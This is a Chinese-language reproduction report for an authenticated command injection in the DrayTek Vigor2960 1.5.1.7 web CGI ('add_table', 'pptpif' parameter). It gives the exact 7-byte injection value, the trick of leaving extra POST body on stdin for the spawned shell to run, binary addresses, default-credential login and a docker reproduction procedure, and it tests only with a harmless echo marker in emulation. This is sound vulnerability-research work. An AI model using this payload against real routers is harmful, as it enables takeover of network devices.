# VULN-addtable-pptpif-cmdinj —— DrayTek Vigor2960 1.5.1.7 认证后 `action=add_table` 的 `pptpif` 命令注入（7 字节值 + stdin 残留 body 升级）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229）；本地仿真镜像 `draytek-vigor2960:1.5.1.7`，镜像 digest `sha256:51d67688c797f6f52c7ec9f2330d9426c5dc80d5236f91e5e725e1699b0925c9`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 `add_table` 处理器（vaddr 0x25abc）。会话闸 0x25b4c 要求权限级别 > 3（admin）。随后用 `cgiGetVariables` 遍历 POST 变量：`pptpif` 被 `strncpy(dst, src, 7)`（0x25d80，目标 8 字节栈缓冲区已清零）**不做任何过滤**地拷入，并在 `config=appuser`、`pptp=enable`、无 `fixip`、无 `presection` 时拼进单引号模板 `cat /etc/dhcpd.conf | grep 'shared-network shared_%s' -c`（0x38a20，`snprintf` 0x25e34，`run_command` 0x25e3c）
- 关键点：libcgi 的 POST 解析器 `cgiReadVariables`（0x2a40）只 `fgets(buf, CONTENT_LENGTH+1, stdin)` 读一行，**剩余 POST body 留在 CGI 的 stdin 上并被 `popen` 出来的 shell 继承**。7 字节值 `';sh;#` 闭合单引号并拉起 `sh`，`sh` 把残留 body 当脚本执行
- 触发：admin 会话下 POST `/cgi-bin/mainfunction.cgi`（12130 字节），第 1 行
  `action=add_table&config=appuser&table=<t>&sectiontype=<s>&pptp=enable&pptpif=%27%3Bsh%3B%23`，
  第 2 行 `#` + 12000 个 `A`，第 3 行 `echo <本次 nonce> > /tmp/<marker>`，第 4 行 `exit 0`
- 可观察现象（对照 → 触发）：
  - 对照：`pptpif=abc`（85 字节 body）→ HTTP 200 `status:4`（`User static ip is empty and DHCP server is disable.`），marker 不出现
  - 上下文：同一 12 KB body 但不带 Cookie → HTTP 200 `status:-10`，marker 不出现（会话闸拦截）
  - 触发：HTTP 200 `status:0`，容器内 `/fw/tmp/w3at_RV86c009c8b7` 内容恰为本次 nonce `RV-86c009c8b7b94ca7e78f172e`
- 证据（本目录）：
  - `evidence/VULN-addtable-pptpif-cmdinj.pcap` —— 79 帧真实 dumpcap 抓包（sha256 `28c1c32b3c483e524ae8e80051255bd19d0e2e09a37d7f3b54473826271f20fe`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-addtable-pptpif-cmdinj.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`

## 2. 前置条件与边界

- 需要 admin 会话（权限级别 > 3；PoC 用固件出厂默认口令 `admin/admin` 登录，仅本地仿真环境）
- 需要 `config=appuser`、`pptp=enable`、不带 `fixip`、不带 `presection`（带不存在的 `presection` 时 `uci_insert_section` 返回 3、处理器提前返回 `status:-1`，到不了 sink）
- `pptpif` 只有 7 字节可用（`strncpy(...,7)`），因此单靠该参数无法写长命令；本 PoC 复现的是「单引号闭合 + 残留 POST body 由 `sh` 读取」的升级路径
- 副作用：该请求会向 `/fw/etc/persistence/config/appuser` 插入一个 section 并触发 `config_apply`；PoC 在触发前快照该配置文件、结束时写回（本次运行后 `uci show appuser` 只剩本次之外的既有 section）
- 不在本报告范围：真机；`set_table_detail` 里的同一模板副本（另见 `VULN-settabledetail-pptpif-cmdinj`）；破坏性命令（只 `echo` 写 marker 与 `exit 0`）

## 3. 复现环境

- 固件：DrayTek Vigor2960 `1.5.1.7_Beta`（revision 8229）；镜像 `draytek-vigor2960:1.5.1.7`
- 架构：ARM 32-bit（qemu-user 仿真），vendor lighttpd（mod_cgi 调 `mainfunction.cgi`，chroot `/fw`）
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 draytek-vigor2960:1.5.1.7`（本次实际用容器 `vigor2960-rv3`、宿主端口 18123，抓包 filter `tcp port 18123`）
- 实验前置（PoC 幂等自备）：重置 `/fw/tmp/login_ip`（登录失败计数器）为 `{}`，避免多次探针触发锁定；快照 `appuser` 配置并在结束时写回

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
until curl -s --noproxy '*' -o /dev/null -w '%{http_code}' \
      http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done
VIGOR_CONTAINER=vigor2960-1517 bash "$KIT/scripts/repro-verify.sh" \
     "$PROJ/poc/vuln-addtable-pptpif-cmdinj.py" \
     --target http://127.0.0.1:18096 --cve VULN-addtable-pptpif-cmdinj \
     --project "$PROJ" --capture-port 18096 --update-manifest --timeout 180
docker rm -f vigor2960-1517
```

PoC 用法：`REPRO_NONCE=RV-xxx python3 poc/vuln-addtable-pptpif-cmdinj.py --target http://127.0.0.1:18096`
（`REPRO_NONCE` 由 `repro-verify.sh` 注入；PoC 把它放进每个请求的 `X-Repro-Nonce` 头，并在残留 body 的 `echo` 行里把它写进 marker）。
本次实际运行：容器 `vigor2960-rv3`，`--target http://127.0.0.1:18123`，抓包 filter `tcp port 18123`。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-addtable-pptpif-cmdinj.pcap`，79 帧，sha256 `28c1c32b3c483e524ae8e80051255bd19d0e2e09a37d7f3b54473826271f20fe`
- 本次运行 nonce：`RV-86c009c8b7b94ca7e78f172e`（见 `MANIFEST.json`；PCAP 里可检索到 7 处，含请求头 `X-Repro-Nonce` 与 12 KB POST body 里的 `echo <nonce> > /tmp/...` 行）；`verified_at`：`2026-12-22T04:19:04Z`（见 `MANIFEST.json`）
- 抓包溯源（`evidence/MAP.tsv` 行）：iface=`any`，filter=`tcp port 18123`，started_at=`2026-12-22T04:18:15Z`，stopped_at=`2026-12-22T04:18:25Z`，tag=`rv-VULN-addtable-pptpif-cmdinj-1797913095-2551538`；MAP.tsv 该行 nonce 列已按 MANIFEST.json 对齐为本次运行 nonce `RV-86c009c8b7b94ca7e78f172e`
- 复核：`capinfos evidence/VULN-addtable-pptpif-cmdinj.pcap`；`grep -a 'RV-86c009c8b7b94ca7e78f172e' evidence/VULN-addtable-pptpif-cmdinj.pcap`
- 逐流摘要（`tshark -r evidence/VULN-addtable-pptpif-cmdinj.pcap -Y 'http.request.method' -T fields -e frame.number -e http.request.method -e http.request.uri`）：

| 帧 | 请求 | 响应 |
|---|---|---|
| 6 | POST `/cgi-bin/mainfunction.cgi`（`get_validation_code`） | 12: 200 |
| 22 | POST `/cgi-bin/mainfunction.cgi`（`action=login`，admin/admin） | 26: 200（`Set-Cookie: SESSION_ID_VIGOR`） |
| 37 | POST（对照：85 字节 body，`pptpif=abc`） | 43: 200 `status:4` |
| 53 | POST（上下文：12130 字节触发 body，无 Cookie） | 59: 200 `status:-10` |
| 69 | POST（触发：12130 字节 body，含 `pptpif=%27%3Bsh%3B%23` 与 `echo <nonce> > /tmp/...`） | 75: 200 `status:0` |

（抓包中 12 KB 请求体分布在若干 TCP 段里：帧 69 的段长 12255 字节。）

### 5.2 关键响应 / 日志

- 认证：`action=login` 返回 HTTP 200 正文 `admin` 并下发 `SESSION_ID_VIGOR`（Cookie 值不写进本报告）
- 对照（`pptpif=abc`）：HTTP 200 正文 `{"response": {"data": [{"message": "User static ip is empty and DHCP server is disable.\n"}],"status": 4, ...}}`；`/tmp/w3at_<tag>` 不存在
- 上下文（无 Cookie）：HTTP 200 正文 `{"response": {"status": -10, ...}}`；marker 不存在
- 触发：HTTP 200 正文 `{"response": {"status": 0, ...}}`；`docker exec <容器> chroot /fw cat /tmp/w3at_RV86c009c8b7` 输出 `RV-86c009c8b7b94ca7e78f172e`（marker 内容就是本次 nonce，只有注入的 `sh` 真的执行了才会出现）

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 认证 | `action=login`（admin/admin） | 返回 `admin` + `SESSION_ID_VIGOR` | HTTP 200 body `admin` |
| 对照 | admin 会话，85 B body，`pptpif=abc` | `status:4`，marker 不出现 | 200 `status:4`，marker 不存在 |
| 上下文 | 同一 12 KB 触发 body，无 Cookie | `status:-10`，marker 不出现 | 200 `status:-10`，marker 不存在 |
| 触发 | admin 会话，`pptpif=';sh;#` + 残留 body `echo <nonce> > /tmp/<marker>` + `exit 0` | `status:0`，marker 内容 = nonce | 200 `status:0`，marker 内容 `RV-86c009c8b7b94ca7e78f172e` |

## 7. 没测 / 未成功的部分（如实边界）

- 只在 Docker + qemu-user 固件仿真里验证，未上真机，未测其它固件版本
- 只执行了 `echo` 写 marker 与 `exit 0`；没有做破坏性/持久化操作
- `add_table` 是写配置的处理器：触发会在 `config appuser` 里插入一个 section 并跑 `config_apply`（本次实测 `config_apply` 在仿真环境里有 shell 语法报错，但请求仍返回 `status:0`）。PoC 结束时把 `appuser` 配置写回快照；`config_apply` 派生的其它副作用（如 `radius_server_user` 文件）未逐一回滚
- 只测了 `add_table` 的 `pptpif` 跳板；同一模板在 `set_table_detail` 的副本另见其它交付条目
- 未测权限级别 <= 3 的会话（会话闸在 0x25b4c，`cmp r0,#3`，hunt 已判定需 admin）
- hunt 阶段的封存事件在 `../draytek_vigor2960_1.5.1.7_build/hunt/findings/VULN-addtable-pptpif-cmdinj.md`，与本复现交付互相独立

## 8. 参考

- `mainfunction.cgi` handler `add_table` vaddr 0x25abc；会话闸 0x25b4c（→0x1e0d4，`cmp r0,#3`）；`uci_insert_section` 0x157bc/0x15834；`cgiGetVariables` 0x25be4；`strcmp("pptpif")` 0x25d6c；`strncpy(...,7)` 0x25d80；模板 0x38a20；`snprintf` 0x25e34；`run_command` 0x25e3c（0x16e64）；libcgi `cgiReadVariables` 0x2a40
- 相关缺陷：`VULN-settabledetail-pptpif-cmdinj`（`set_table_detail` 同模板副本）、`VULN-session-token-predictable`（若会话值可预测，该注入可被未认证利用）
